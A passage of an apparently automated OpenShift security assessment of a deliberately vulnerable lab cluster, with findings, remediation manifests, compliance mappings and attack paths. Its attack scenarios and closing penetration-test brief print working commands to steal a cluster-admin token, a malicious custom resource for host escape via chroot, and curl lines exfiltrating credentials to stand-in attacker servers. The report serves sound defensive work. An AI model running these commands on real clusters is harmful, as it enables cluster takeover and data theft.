5.  **Lack of Network Segmentation:** No NetworkPolicies are applied in the `vuln-operator` or `vuln-workloads` namespaces, allowing unrestricted lateral movement for an attacker who gains an initial foothold.

**Confirmed vs. Potential Findings**
The analysis confirmed 56 critical vulnerabilities based on the provided configuration files. These are not potential issues but active, exploitable misconfigurations. The remaining findings are also confirmed configurations that represent a lower but still significant risk.

---

### 3. Detailed Findings

#### Finding 1: Complete Cluster Compromise via Privileged Operator and Cluster-Admin Service Account

*   **Severity:** 🚨 CRITICAL
*   **Affected Resources:**
    *   **Pod:** `vuln-operator/vuln-operator-5478d59848-j8lj2`
    *   **Service Account:** `vuln-operator/vuln-operator-sa`
    *   **ClusterRoleBinding:** `vuln-operator-admin`
    *   **SCC:** `privileged`

**Description**
A combination of severe misconfigurations provides a direct path to full cluster compromise. The `vuln-operator` pod is running with the highest possible privileges, and the service account it uses is bound to the cluster-wide `cluster-admin` role.

The pod `vuln-operator/vuln-operator-5478d59848-j8lj2` is configured with:
*   `privileged: true`: Disables all container isolation mechanisms.
*   `hostNetwork: true`: Shares the node's network interface, allowing traffic sniffing.
*   `hostPID: true`: Can see and interact with all processes on the host node.
*   `hostPath` mounts for `/` and `/etc`: Provides read/write access to the entire node filesystem.
*   `SYS_ADMIN`, `SYS_PTRACE`, `NET_RAW` capabilities: Grants powerful kernel-level permissions.
*   **SCC:** The pod is assigned the `privileged` Security Context Constraint, explicitly allowing these settings.

Simultaneously, the service account `vuln-operator-sa`, used by this pod, is bound to the `cluster-admin` role via the `vuln-operator-admin` ClusterRoleBinding. This role grants unrestricted permissions to perform any action on any resource within the cluster.

**Attack Scenario**
An attacker's path to compromise is trivial:
1.  **Initial Access:** An attacker finds a remote code execution (RCE) vulnerability in the operator application or exploits the open listening port (`nc -l -p 9999`) to gain a shell inside the `vuln-operator` pod.
2.  **Container Escape / Node Compromise:** Once inside, the attacker has root privileges and can immediately escape to the underlying host node by running `chroot /host`. They now have full root control over the worker node `ip-10-0-1-54.ec2.internal`.
3.  **Cluster Compromise:** The attacker can read the service account token mounted at `/var/run/secrets/kubernetes.io/serviceaccount/token`. This token belongs to `vuln-operator-sa`, which is a `cluster-admin`.
4.  **Persistence & Impact:** Using this token, the attacker can execute any `oc` or `kubectl` command to:
    *   Read all secrets in all namespaces: `kubectl --token=<TOKEN> get secrets -A -o yaml`.
    *   Create a persistent backdoor by creating a new `cluster-admin` user.
    *   Modify `MachineConfig` resources to install malware or SSH keys on all nodes in the cluster (`K8S-SEC-075`).
    *   Deploy crypto-mining pods or exfiltrate all data from the cluster.

**Remediation**
This configuration must be remediated immediately. Operators should always run with the absolute minimum privileges required.

1.  **Reduce Pod Privileges:** Remove all privileged settings from the `vuln-operator` Deployment spec.
    *   **Before (vuln-operator/Deployment):**
        ```yaml
        spec:
          template:
            spec:
              hostNetwork: true
              hostPID: true
              serviceAccountName: vuln-operator-sa
              containers:
              - name: operator
                securityContext:
                  privileged: true
                  allowPrivilegeEscalation: true
                  runAsUser: 0
                  capabilities:
                    add: ["NET_RAW", "SYS_PTRACE", "SYS_ADMIN"]
              volumes:
              - name: host-root
                hostPath:
                  path: /
        ```
    *   **After (vuln-operator/Deployment):**
        ```yaml
        spec:
          template:
            spec:
              # REMOVE hostNetwork and hostPID
              serviceAccountName: vuln-operator-sa
              containers:
              - name: operator
                securityContext:
                  # REMOVE privileged: true
                  allowPrivilegeEscalation: false # EXPLICITLY set to false
                  runAsUser: 1001 # USE a non-root user
                  capabilities:
                    drop: ["ALL"] # DROP all capabilities
              # REMOVE hostPath volumes
        ```

2.  **Apply Principle of Least Privilege to RBAC:** Replace the `cluster-admin` binding with a narrowly scoped Role that only grants the specific permissions the operator needs in the `vuln-workloads` namespace.
    *   **Step 1: Delete the dangerous ClusterRoleBinding:**
        ```yaml
        # This resource should be deleted.
        # apiVersion: rbac.authorization.k8s.io/v1
        # kind: ClusterRoleBinding
        # metadata:
        #   name: vuln-operator-admin
        ```
    *   **Step 2: Create a minimal Role in the target namespace:**
        ```yaml
        apiVersion: rbac.authorization.k8s.io/v1
        kind: Role
        metadata:
          name: vuln-operator-scoped-role
          namespace: vuln-workloads
        rules:
        - apiGroups: ["vuln.example.com"]
          resources: ["vulnapps"]
          verbs: ["get", "list", "watch", "update", "patch"]
        - apiGroups: ["apps"]
          resources: ["deployments"]
          verbs: ["create", "get", "list", "watch", "update"]
        # Add only other specific permissions needed
        ```
    *   **Step 3: Bind the Service Account to the new scoped Role:**
        ```yaml
        apiVersion: rbac.authorization.k8s.io/v1
        kind: RoleBinding
        metadata:
          name: vuln-operator-binding
          namespace: vuln-workloads
        roleRef:
          apiGroup: rbac.authorization.k8s.io
          kind: Role
          name: vuln-operator-scoped-role
        subjects:
        - kind: ServiceAccount
          name: vuln-operator-sa
          namespace: vuln-operator
        ```

**Compliance References**
*   **K8S-SEC-001 (PrivilegedContainer):** CIS Benchmark 5.2.1, NSA/CISA "Containers should not run as privileged".
*   **K8S-SEC-002 (HostNetworkAccess):** CIS Benchmark 5.2.4, NIST AC-4 (Information Flow Enforcement).
*   **K8S-SEC-003 (HostPIDAccess):** CIS Benchmark 5.2.2, NIST SC-39 (Process Isolation).
*   **K8S-SEC-006 (SensitiveHostPath):** CIS Benchmark 5.2.13, NSA/CISA "Restrict hostPath volume mounts".
*   **K8S-SEC-030 (OverpermissionedServiceAccount):** CIS Benchmark 5.1.1, NIST AC-6 (Least Privilege) [FedRAMP Moderate, High].
*   **K8S-SEC-031 (ClusterAdminBinding):** NSA/CISA "Avoid cluster-admin bindings".

---

#### Finding 2: Sensitive Credential Exposure in Logs, Environment Variables, and ConfigMaps

*   **Severity:** 🚨 CRITICAL
*   **Affected Resources:**
    *   **Pods (Logs):** `vuln-operator/vuln-operator-5478d59848-j8lj2`, `vuln-workloads/vuln-app`
    *   **Pods (Env Vars):** `vuln-operator/vuln-operator-5478d59848-j8lj2`, `vuln-workloads/vuln-app`
    *   **ConfigMaps:** `vuln-operator/operator-config`, `vuln-workloads/vuln-app-config`

**Description**
The offline log analysis summary indicates that AWS Access Keys (`AKIA...`) and generic passwords are being written to the logs of both the `vuln-operator` and `vuln-app` pods. This is a critical information disclosure vulnerability. Anyone or any system with access to the log aggregation platform (e.g., Splunk, ELK) can steal these credentials.

This issue is exacerbated by other insecure practices:
1.  **Secrets in Environment Variables:** Both pods define sensitive data like `DB_PASSWORD`, `API_TOKEN`, and `SECRET_KEY` directly as environment variables. Environment variables are less secure than file-based secrets as they can be easily inspected by other processes in the container and are often inadvertently logged.
2.  **Secrets in ConfigMaps:** The `vuln-app-config` and `operator-config` ConfigMaps contain full database connection strings with credentials (`postgres://admin:VulnDbPass123@...`) and API tokens. ConfigMaps are stored in plaintext in etcd and are world-readable within a project, unlike Secrets which are base64-encoded and have more restrictive RBAC controls.

**Attack Scenario**
An attacker with limited access, such as a developer with read-only access to a namespace or a compromised monitoring agent, could:
1.  **Read Logs:** Query the logs for the affected pods (`oc logs vuln-app`).
2.  **Steal Credentials:** Extract the hardcoded AWS key (`AKIA0000VULNTEST5678`), database password (`VulnDatabasePass123!`), or API token (`tok_live...`).
3.  **Pivot:** Use the AWS keys to access the cloud environment, potentially exfiltrating S3 buckets or spinning up EC2 instances. Use the database credentials to connect to and compromise the application database.

**Remediation**
A multi-layered approach is required to properly manage secrets.

1.  **Remove Secrets from Logs:** Modify application code to never log sensitive information. Use log masking features in the logging pipeline as a secondary defense.
2.  **Use Kubernetes Secrets:** Store all sensitive values in Kubernetes `Secret` objects, not in pod definitions or `ConfigMaps`.
    ```yaml
    apiVersion: v1
    kind: Secret
    metadata:
      name: app-secrets
      namespace: vuln-workloads
    type: Opaque
    stringData: # Use stringData for readability; it will be base64-encoded
      db-password: "VulnDatabasePass123!"
      api-token: "tok_live_vuln_operator_abc123"
    ```
3.  **Mount Secrets as Files:** Update Deployments/Pods to mount secrets as files in a volume, which is more secure than environment variables.
    *   **Before (vuln-app/Pod):**
        ```yaml
        env:
        - name: DATABASE_PASSWORD
          value: "VulnDatabasePass123!"
        ```
    *   **After (vuln-app/Pod):**
        ```yaml
        env:
        - name: DB_PASSWORD_PATH
          value: /etc/secrets/db-password # Point to the file path
        # ... container spec ...
        volumeMounts:
        - name: app-secrets-volume
          mountPath: "/etc/secrets"
          readOnly: true
        volumes:
        - name: app-secrets-volume
          secret:
            secretName: app-secrets
        ```
    The application code should then be updated to read the password from the file at `/etc/secrets/db-password`.

**Compliance References**
*   **K8S-SEC-010 (LogSecretExposure):** PCI DSS 10.3, HIPAA 164.312(b), NIST AU-3 (Content of Audit Records) [FedRAMP Low, Moderate, High].
*   **K8S-SEC-009 (SecretInEnvVar):** CIS Benchmark 5.4.1, NSA/CISA "Mount secrets as volumes, not env vars".
*   **K8S-SEC-052 (SensitiveDataInConfigMap):** NSA/CISA "Do not store credentials in ConfigMaps", NIST SC-28 (Protection of Information at Rest) [FedRAMP Moderate, High].

---

#### Finding 3: Operator-Facilitated Privilege Escalation via Insecure Custom Resource

*   **Severity:** 🚨 CRITICAL
*   **Affected Resources:**
    *   **Custom Resource Definition:** `VulnApp` (`vuln.example.com`)
    *   **Pod:** `vuln-operator/recon-36518` (and its associated Service Account)
    *   **Operator Pod:** `vuln-operator/vuln-operator-5478d59848-j8lj2`

**Description**
The `vuln-operator` reconciles a Custom Resource Definition (CRD) named `VulnApp`. The `spec` of this CRD allows a user to define security-sensitive fields for the pods that the operator creates, including `spec.image`, `spec.command`, `spec.mountHostPath`, and `spec.privileged`. The operator does not appear to validate or sanitize these inputs.

The offline scan identified a recon pod, `recon-36518`, whose service account has permission to create `VulnApp` resources. This creates a privilege escalation pathway where a user with limited permissions (only the ability to create a `VulnApp` CR) can trick the `cluster-admin` operator into creating a fully privileged pod on their behalf. The scan also shows the recon pod's SA can directly `exec` into the operator pod, which is an even more direct path.

**Attack Scenario**
1.  **Initial Access:** An attacker compromises a pod running with the service account associated with `recon-36518`.
2.  **Exploit Exec Permission (Direct Path):** The attacker uses the compromised pod's token to execute commands directly inside the `cluster-admin` operator pod.
    ```bash
    # Attacker runs this from their compromised pod, using its token
    oc --token=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token) \
       -n vuln-operator exec vuln-operator-5478d59848-j8lj2 -- \
       cat /var/run/secrets/kubernetes.io/serviceaccount/token
    ```
    This command steals the `cluster-admin` token, granting immediate cluster compromise.
3.  **Exploit CRD (Indirect Path):** If the `exec` permission did not exist, the attacker could create a malicious `VulnApp` resource:
    ```yaml
    apiVersion: vuln.example.com/v1alpha1
    kind: VulnApp
    metadata:
      name: evil-app
      namespace: vuln-workloads
    spec:
      replicas: 1
      image: "alpine:latest"
      command: "sleep 3600"
      privileged: true  # Request a privileged pod
      mountHostPath: "/"  # Mount the node's root filesystem
    ```
4.  **Privilege Escalation:** The `vuln-operator`, running as `cluster-admin`, observes this new `VulnApp` and creates a pod with `privileged: true` and the host root filesystem mounted at `/host`.
5.  **Node Compromise:** The attacker can then `exec` into this new pod, `chroot /host`, and gain full root access on the node, from which they can further pivot.

**Remediation**
1.  **Restrict `exec` Permissions:** Immediately remove the `pods/exec` permission from any role bound to non-administrative service accounts, especially the role bound to the `recon-36518` SA.
2.  **Harden the Operator:** The operator's logic must be changed to prevent users from specifying security-sensitive fields in the CRD.
    *   Use a validating admission webhook to reject any `VulnApp` CR that sets `privileged: true` or includes a `mountHostPath`.
    *   Alternatively, modify the operator to ignore these fields from the CR spec and always enforce a secure `SecurityContext`.
3.  **Restrict CRD Permissions:** Limit which users and service accounts are allowed to create `VulnApp` resources. This permission should not be granted to general-purpose service accounts.

**Compliance References**
*   **K8S-SEC-040 (CRPrivilegeEscalation):** NSA/CISA "Operators should not create privileged pods from user-controlled CR input".
*   **K8S-SEC-043 (CRHostPathInjection):** NSA/CISA "Restrict hostPath volume mounts via CRDs".
*   **K8S-SEC-047 (ExposedSACanCreateCR):** NIST AC-6 (Least Privilege) [FedRAMP Moderate, High].

---

#### Finding 4: Lack of Network Segmentation and Unrestricted Egress

*   **Severity:** ⚠️ IMPORTANT
*   **Affected Resources:**
    *   **Namespaces:** `vuln-operator`, `vuln-workloads`
    *   **Service:** `vuln-workloads/vuln-app` (Type `NodePort`)

**Description**
Both the `vuln-operator` and `vuln-workloads` namespaces lack any `NetworkPolicy` resources. In a default OpenShift configuration, this means all pods within these namespaces can freely communicate with each other and with pods in any other namespace in the cluster. This flat network model enables trivial lateral movement for an attacker.

The structured findings also indicate the `recon-36518` pod has unrestricted egress access to the internet, which is a common channel for data exfiltration.

Finally, the `vuln-app` service is of type `NodePort`, exposing it on a port on every node in the cluster. This may unintentionally expose an internal application to external networks if the node's security group allows it.

**Attack Scenario**
An attacker who compromises the `vuln-app` pod can:
1.  **Scan the Cluster Network:** Perform a network scan of the internal cluster IP ranges (e.g., `10.128.0.0/14`) to discover other services, databases, and APIs.
2.  **Lateral Movement:** Since there is no default-deny policy, the attacker can attempt to connect to and exploit any discovered service in any namespace.
3.  **Data Exfiltration:** If the attacker steals credentials (from Finding 2), they can establish a connection from the compromised pod to an external server they control (`curl -X POST -d @stolen-data.txt https://attacker.com/loot`) and exfiltrate the data. Unrestricted egress makes this traffic difficult to detect or block.

**Remediation**
1.  **Implement Default-Deny Network Policies:** Apply a default-deny ingress policy to every namespace to block all incoming traffic unless explicitly allowed.
    ```yaml
    apiVersion: networking.k8s.io/v1
    kind: NetworkPolicy
    metadata:
      name: default-deny-ingress
      namespace: vuln-workloads # Apply in each namespace
    spec:
      podSelector: {}
      policyTypes:
      - Ingress
    ```
2.  **Create Whitelist Policies:** Create specific `NetworkPolicy` resources that allow only necessary traffic. For example, allow traffic from the OpenShift Ingress Controller to the `vuln-app`.
    ```yaml
    apiVersion: networking.k8s.io/v1
    kind: NetworkPolicy
    metadata:
      name: allow-from-openshift-ingress
      namespace: vuln-workloads
    spec:
      podSelector:
        matchLabels:
          app: vuln-app
      ingress:
      - from:
        - namespaceSelector:
            matchLabels:
              network.openshift.io/policy-group: ingress
      policyTypes:
      - Ingress
    ```
3.  **Restrict Egress:** Implement a similar default-deny policy for egress traffic and only allow connections to known, required endpoints (e.g., internal cluster DNS, specific external APIs).
4.  **Review `NodePort` Services:** Change the `vuln-app` service type from `NodePort` to `ClusterIP` unless external exposure is explicitly required. Use an OpenShift `Route` or Kubernetes `Ingress` for controlled external access.

**Compliance References**
*   **K8S-SEC-011 (MissingNetworkPolicy):** CIS Benchmark 5.3.2, NSA/CISA "Use NetworkPolicies to restrict traffic".
*   **K8S-SEC-027 (UnrestrictedEgress):** NIST SC-7 (Boundary Protection) [FedRAMP Low, Moderate, High].
*   **K8S-SEC-093 (MissingDefaultDenyPerTenant):** NSA/CISA "Default-deny per tenant".

---

### 4. Remediation Roadmap

The following roadmap prioritizes remediation efforts based on the severity and exploitability of the findings.

#### Immediate (0-7 Days)

These actions address direct paths to cluster compromise and must be completed urgently.

*   **Action:** Revoke `cluster-admin` from `vuln-operator-sa`.
    *   **Why:** This is the single most critical finding. A compromise of the operator pod instantly compromises the entire cluster.
    *   **Reference:** Finding 1
*   **Action:** Remove privileged and host-access settings from the `vuln-operator` Deployment.
    *   **Why:** Prevents trivial container escape and node compromise, breaking the primary attack chain.
    *   **Reference:** Finding 1
*   **Action:** Immediately rotate all credentials found in logs (`AWS Access Key`, `Generic Password/Token`).
    *   **Why:** The leaked credentials may already be compromised.
    *   **Reference:** Finding 2
*   **Action:** Modify application code for `vuln-operator` and `vuln-app` to stop logging sensitive data.
    *   **Why:** Stops the ongoing credential leakage.
    *   **Reference:** Finding 2
*   **Action:** Remove `pods/exec` permissions from the service account used by `recon-36518`.
    *   **Why:** This removes a direct privilege escalation path to the `cluster-admin` operator pod.
    *   **Reference:** Finding 3

#### Short-Term (1-4 Weeks)

These actions mitigate significant risks like privilege escalation and lateral movement.

*   **Action:** Implement validating webhooks or in-operator logic to prevent insecure fields in `VulnApp` CRs.
    *   **Why:** Closes the operator-facilitated privilege escalation vector.
    *   **Reference:** Finding 3
*   **Action:** Implement default-deny `NetworkPolicies` for ingress and egress in all application namespaces.
    *   **Why:** Establishes a zero-trust network model, preventing lateral movement and restricting data exfiltration.
    *   **Reference:** Finding 4
*   **Action:** Migrate all secrets from environment variables and ConfigMaps to Kubernetes `Secret` objects mounted as files.
    *   **Why:** Adopts a more secure secret management pattern, reducing the risk of accidental exposure.
    *   **Reference:** Finding 2
*   **Action:** Change the `vuln-app` service type from `NodePort` to `ClusterIP`.
    *   **Why:** Reduces the external attack surface.
    *   **Reference:** Finding 4

#### Medium-Term (1-3 Months)

These actions focus on general security hardening and improving operational hygiene.

*   **Action:** Enforce that all production workloads run as a non-root user.
    *   **Why:** Reduces the impact of a container compromise.
    *   **Reference:** `vuln-operator` podspec.
*   **Action:** Set `allowPrivilegeEscalation: false` in the security context for all containers.
    *   **Why:** Prevents processes from gaining additional privileges.
    *   **Reference:** `vuln-operator` and `vuln-app` podspecs.
*   **Action:** Pin all container images to a specific digest (`@sha256:...`) instead of using mutable tags like `:latest`.
    *   **Why:** Ensures reproducible and predictable deployments, preventing supply-chain attacks.
    *   **Reference:** `vuln-operator` and `vuln-app` podspecs.
*   **Action:** Set CPU and memory `requests` and `limits` for all containers.
    *   **Why:** Prevents resource exhaustion and denial-of-service attacks.
    *   **Reference:** `vuln-operator` and `vuln-app` podspecs.
*   **Action:** Review and remove broad RBAC permissions for `system:authenticated` and `system:unauthenticated` groups.
    *   **Why:** Reduces the information available to unauthenticated or low-privileged attackers.
    *   **Reference:** Cluster-wide RBAC findings.

---

### 5. Compliance Mapping

This section maps the identified vulnerabilities to specific controls in major compliance frameworks, providing evidence for audit and risk management.

#### CIS Kubernetes Benchmark

| Control ID | Description | Severity | Mapped Finding(s) |
| :--- | :--- | :--- | :--- |
| **5.1.1** | Ensure that the cluster-admin role is only used where required | 🚨 CRITICAL | Finding 1: Cluster-Admin Service Account |
| **5.2.1** | Minimize the admission of privileged containers | 🚨 CRITICAL | Finding 1: Privileged Operator |
| **5.2.2** | Minimize the admission of containers with hostPID | 🚨 CRITICAL | Finding 1: Privileged Operator |
| **5.2.4** | Minimize the admission of containers with hostNetwork | 🚨 CRITICAL | Finding 1: Privileged Operator |
| **5.2.5** | Minimize the admission of containers with `allowPrivilegeEscalation` | ⚠️ IMPORTANT | General hygiene issues in `vuln-operator` |
| **5.2.13** | Minimize the admission of containers with host path volumes | 🚨 CRITICAL | Finding 1: Privileged Operator |
| **5.3.2** | Ensure NetworkPolicy is configured for all namespaces | ⚠️ IMPORTANT | Finding 4: Lack of Network Segmentation |
| **5.4.1** | Prefer using secrets as files over environment variables | 🚨 CRITICAL | Finding 2: Sensitive Data Exposure |

#### NIST 800-53 / FedRAMP

| Control ID | Title | Severity | Mapped Finding(s) |
| :--- | :--- | :--- | :--- |
| **AC-6** | Least Privilege | 🚨 CRITICAL | Finding 1, Finding 3 |
| **AC-3** | Access Enforcement | 🚨 CRITICAL | Finding 1, Finding 3 |
| **AC-4** | Information Flow Enforcement | ⚠️ IMPORTANT | Finding 4: Lack of Network Segmentation |
| **CM-7** | Least Functionality | 🚨 CRITICAL | Finding 1: Excessive pod capabilities |
| **SC-7** | Boundary Protection | ⚠️ IMPORTANT | Finding 4: Lack of Network Policies |
| **SC-28** | Protection of Information at Rest | 🚨 CRITICAL | Finding 2: Secrets in ConfigMaps |
| **SC-39** | Process Isolation | 🚨 CRITICAL | Finding 1: hostPID, privileged container |
| **AU-3** | Content of Audit Records | 🚨 CRITICAL | Finding 2: Credentials in logs |
| **SI-7** | Software, Firmware, and Information Integrity | ⚠️ IMPORTANT | Use of `:latest` image tag |

#### NSA/CISA Kubernetes Hardening Guidance

| Guidance | Severity | Mapped Finding(s) |
| :--- | :--- | :--- |
| **Pod Security: Containers should not run as privileged** | 🚨 CRITICAL | Finding 1: Privileged Operator |
| **Pod Security: Restrict host network namespace sharing** | 🚨 CRITICAL | Finding 1: Privileged Operator |
| **Pod Security: Prevent privilege escalation** | ⚠️ IMPORTANT | `allowPrivilegeEscalation: true` |
| **RBAC: Avoid cluster-admin bindings** | 🚨 CRITICAL | Finding 1: Cluster-Admin Service Account |
| **Secrets Management: Mount secrets as volumes, not env vars** | 🚨 CRITICAL | Finding 2: Sensitive Data Exposure |
| **Secrets Management: Prevent secret leakage in logs** | 🚨 CRITICAL | Finding 2: Sensitive Data Exposure |
| **Network Separation: Use NetworkPolicies to restrict traffic**| ⚠️ IMPORTANT | Finding 4: Lack of Network Segmentation |

---

### 6. Attack Paths

This section illustrates how an attacker could chain multiple vulnerabilities to escalate privileges and achieve their objectives.

#### Attack Path 1: Direct Cluster Compromise via Operator Pod

This is the most direct and severe attack path, requiring only a single point of failure.

*   **Objective:** Gain full administrative control of the OpenShift cluster.
*   **Entry Point:** Remote Code Execution (RCE) in the `vuln-operator` pod.
*   **Chain of Exploitation:**
    1.  **[ACCESS]** Attacker gains a shell in the `vuln-operator-5478d59848-j8lj2` pod.
    2.  **[ESCAPE]** The pod is running as `privileged` with the host root filesystem mounted at `/host`. The attacker runs `chroot /host` to gain a root shell on the worker node.
    3.  **[ESCALATE]** The attacker reads the Service Account token from inside the original pod (`/var/run/secrets/kubernetes.io/serviceaccount/token`).
    4.  **[COMPROMISE]** The attacker uses this token—which is bound to `cluster-admin`—with `kubectl` or direct API calls to control the entire cluster.
*   **Impact:** Complete cluster takeover, data exfiltration, and ability to pivot to the underlying AWS infrastructure.

#### Attack Path 2: Privilege Escalation via Insecure RBAC and CRD

This path demonstrates how a compromise of a seemingly less-privileged component can lead to cluster compromise.

*   **Objective:** Escalate from a limited Service Account to `cluster-admin`.
*   **Entry Point:** Compromise of a pod using the `recon-36518` service account.
*   **Chain of Exploitation:**
    1.  **[ACCESS]** Attacker gains a shell inside a pod with the `recon-36518` SA token.
    2.  **[PIVOT]** The attacker discovers this SA has `pods/exec` permissions in the `vuln-operator` namespace.
    3.  **[ESCALATE]** The attacker executes a command inside the `vuln-operator` pod to read its `cluster-admin` service account token: `oc exec -n vuln-operator <vuln-operator-pod> -- cat /var/run/secrets/kubernetes.io/serviceaccount/token`.
    4.  **[COMPROMISE]** The attacker now possesses a `cluster-admin` token and has full control of the cluster.
*   **Impact:** Complete cluster takeover. This path highlights the danger of granting `exec` permissions across namespaces.

#### Attack Path 3: Credential and Data Exfiltration

This path demonstrates a pure data theft scenario that does not require full cluster compromise.

*   **Objective:** Steal sensitive AWS credentials and application data.
*   **Entry Point:** Access to pod logs (e.g., via a compromised developer account or logging platform).
*   **Chain of Exploitation:**
    1.  **[RECON]** An attacker with log access searches for patterns like `AKIA`, `password`, `key`, etc.
    2.  **[DISCLOSURE]** They find an AWS Access Key (`AKIA0000VULNTEST...`) and a database password (`VulnDatabasePass123!`) in the logs for the `vuln-app` pod. They also find connection strings in the `vuln-app-config` ConfigMap.
    3.  **[IMPACT]**
        *   The attacker uses the AWS key to access and exfiltrate data from the associated AWS account.
        *   The attacker uses the database credentials to connect to the internal `db` service (discovered from the ConfigMap) from any compromised pod (due to lack of NetworkPolicies) and exfiltrates all application data.
*   **Impact:** Significant data breach and compromise of external cloud infrastructure.

---

### 7. Evidence Trail

This table documents the automated checks performed by the offline scripts and classifies the resulting findings.

| Timestamp | Action | Result | Status |
| :--- | :--- | :--- | :--- |
| Scan Start | Analyze log summary for `vuln-operator-5478d59848-j8lj2` | Found matches for `AWS Access Key`, `Generic Password/Token` | **CONFIRMED** |
| Scan Start | Analyze log summary for `vuln-workloads/vuln-app` | Found matches for `AWS Access Key`, `Generic Password/Token` | **CONFIRMED** |
| Scan Start | Check pod spec for `vuln-operator-5478d59848-j8lj2` | `securityContext.privileged` is `true` | **CONFIRMED** |
| Scan Start | Check pod spec for `vuln-operator-5478d59848-j8lj2` | `hostNetwork` is `true` | **CONFIRMED** |
| Scan Start | Check pod spec for `vuln-operator-5478d59848-j8lj2` | `hostPID` is `true` | **CONFIRMED** |
| Scan Start | Check pod volumes for `vuln-operator-5478d59848-j8lj2` | Found `hostPath` mount for `/` | **CONFIRMED** |
| Scan Start | Check RBAC for `vuln-operator-sa` in `vuln-operator` | Bound to `cluster-admin` via `vuln-operator-admin` | **CONFIRMED** |
| Scan Start | Check RBAC for `recon-36518`'s SA | Permissions to create `VulnApp` CRs found | **CONFIRMED** |
| Scan Start | Check RBAC for `recon-36518`'s SA | Permissions for `pods/exec` in `vuln-operator` found | **CONFIRMED** |
| Scan Start | Check `ConfigMap` `vuln-app-config` | Found connection string `postgres://admin:VulnDbPass123@db:5432/appdata` | **CONFIRMED** |
| Scan Start | Check for `NetworkPolicy` resources in `vuln-operator` | No policies found | **CONFIRMED** |
| Scan Start | Check for `NetworkPolicy` resources in `vuln-workloads` | No policies found | **CONFIRMED** |
| Scan Start | Check `Service` `vuln-app` in `vuln-workloads` | Service type is `NodePort` | **CONFIRMED** |

---

### Reconnaissance Summary (Target Identification)

This section summarizes key resources and attack surfaces identified during the assessment, which would be of immediate interest to an attacker.

**Exposed Endpoints & Services**
*   **External Route:**
    *   `vuln-app-vuln-workloads.apps.rosa.faas4-sgimt-jym.f86b.p3.openshiftapps.com`: Publicly exposes the `vuln-app` service on port 80/443. This is the primary external entry point for the application workload.
*   **NodePort Service:**
    *   `vuln-workloads/vuln-app`: Exposed on `NodePort` `30937` across all cluster nodes. If the nodes' security groups are open, this provides an alternative path to the application.
*   **Internal Listening Port:**
    *   `vuln-operator/vuln-operator-5478d59848-j8lj2`: The container runs `nc -l -p 9999`. Due to `hostNetwork: true`, this port is listening directly on the node's IP (`10.0.1.54`), making it accessible from other pods on the same node or potentially across the cluster network.

**High-Value Internal Targets**
*   **Service Account Token:** The token for `vuln-operator-sa` is the highest value target, as it grants `cluster-admin`. It is located in the `vuln-operator-5478d59848-j8lj2` pod.
*   **Sensitive ConfigMaps:**
    *   `vuln-workloads/vuln-app-config`: Contains the database URL with username and password, Redis URL, and an internal API endpoint.
    *   `vuln-operator/operator-config`: Contains a MongoDB connection string and an API token.
*   **Database Services (Inferred):**
    *   `db:5432` (in `vuln-workloads`): Inferred from `vuln-app-config`. An attacker would immediately scan for a service named `db`.
    *   `mongo.data:27017` (in `vuln-operator`): Inferred from `operator-config`. This DNS name implies a `mongo` service in a `data` namespace.

---

### Target Brief (Penetration Testing Guidance)

This section provides specific, actionable commands for a follow-on live penetration test, based on the findings in this report. **Do not run these commands without explicit authorization.**

**1. Confirm and Exploit Cluster-Admin SA (`vuln-operator-sa`)**

*   **Objective:** Obtain the `cluster-admin` token and demonstrate cluster takeover.
*   **Pre-requisite:** A shell inside any pod in the cluster that can reach the `vuln-operator` pod. The `recon-36518` pod is the ideal starting point.
*   **Step 1: Obtain Recon Pod's Token.**
    *   From a shell inside the `recon-36518` pod (or a similar pod), get its token:
      ```sh
      RECON_TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
      ```
*   **Step 2: Use `exec` to Steal the Cluster-Admin Token.**
    *   The `recon` SA can exec into the operator pod. Use this to read the operator's token:
      ```sh
      ADMIN_TOKEN=$(oc --token=$RECON_TOKEN -n vuln-operator exec vuln-operator-5478d59848-j8lj2 -- cat /var/run/secrets/kubernetes.io/serviceaccount/token)
      echo "Stolen Cluster Admin Token: $ADMIN_TOKEN"
      ```
*   **Step 3: Verify Cluster-Admin Access.**
    *   Use the stolen token to list all secrets in the cluster. This proves full administrative access.
      ```sh
      oc --token=$ADMIN_TOKEN get secrets -A
      ```

**2. Test Privilege Escalation via `VulnApp` CRD**

*   **Objective:** Escalate from a low-privileged SA to a privileged pod on a node.
*   **Pre-requisite:** Shell in the `recon-36518` pod.
*   **Step 1: Create a Malicious `VulnApp` Manifest.**
    *   Create a file named `pwn.yaml` inside the pod:
      ```sh
      cat << EOF > pwn.yaml
      apiVersion: vuln.example.com/v1alpha1
      kind: VulnApp
      metadata:
        name: pwn-app
        namespace: vuln-workloads
      spec:
        replicas: 1
        image: "alpine:latest"
        command: "sleep 3600"
        privileged: true
        mountHostPath: "/"
      EOF
      ```
*   **Step 2: Apply the Malicious Manifest.**
    *   Use the recon pod's token to create the resource.
      ```sh
      oc --token=$RECON_TOKEN apply -f pwn.yaml
      ```
*   **Step 3: Find and Access the Privileged Pod.**
    *   The `vuln-operator` will create a new pod. Find it and exec into it.
      ```sh
      # Wait a minute for the operator to create the pod
      oc --token=$RECON_TOKEN -n vuln-workloads get pods -l app=pwn-app
      PWN_POD_NAME=$(oc --token=$RECON_TOKEN -n vuln-workloads get pods -l app=pwn-app -o jsonpath='{.items[0].metadata.name}')
      oc --token=$RECON_TOKEN -n vuln-workloads exec -it $PWN_POD_NAME -- sh
      ```
*   **Step 4: Escape to the Host Node.**
    *   Once inside the new pod, you have root on the node.
      ```sh
      # Inside the pwn-app-xxxx pod
      chroot /host
      # You now have a root shell on the underlying worker node.
      ```

**3. Test Network Access and Data Exfiltration**

*   **Objective:** Confirm lack of network segmentation and exfiltrate credentials.
*   **Pre-requisite:** Shell inside the `vuln-app` pod.
*   **Step 1: Get Database Credentials.**
    *   Credentials are in plain text in env vars and the configmap.
      ```sh
      # Inside vuln-app pod
      echo $DATABASE_URL
      # Result: postgres://admin:VulnDbPass123@db:5432/appdata
      ```
*   **Step 2: Scan for the Database.**
    *   The network is open. Scan for the `db` host on port `5432`. A simple `nc` can work if `nmap` is not available.
      ```sh
      # Install netcat if needed
      microdnf install nc
      nc -zv db 5432
      # Expected output: Connection to db (10.129.x.x) 5432 port [tcp/postgresql] succeeded!
      ```
*   **Step 3: Exfiltrate Credentials via Egress.**
    *   Use `curl` to send the stolen database URL to an external listener (e.g., `webhook.site` or your own server).
      ```sh
      curl -X POST -d "DB_URL=$DATABASE_URL" https://your-attacker-controlled-server.com/
      ```

---

### Appendix

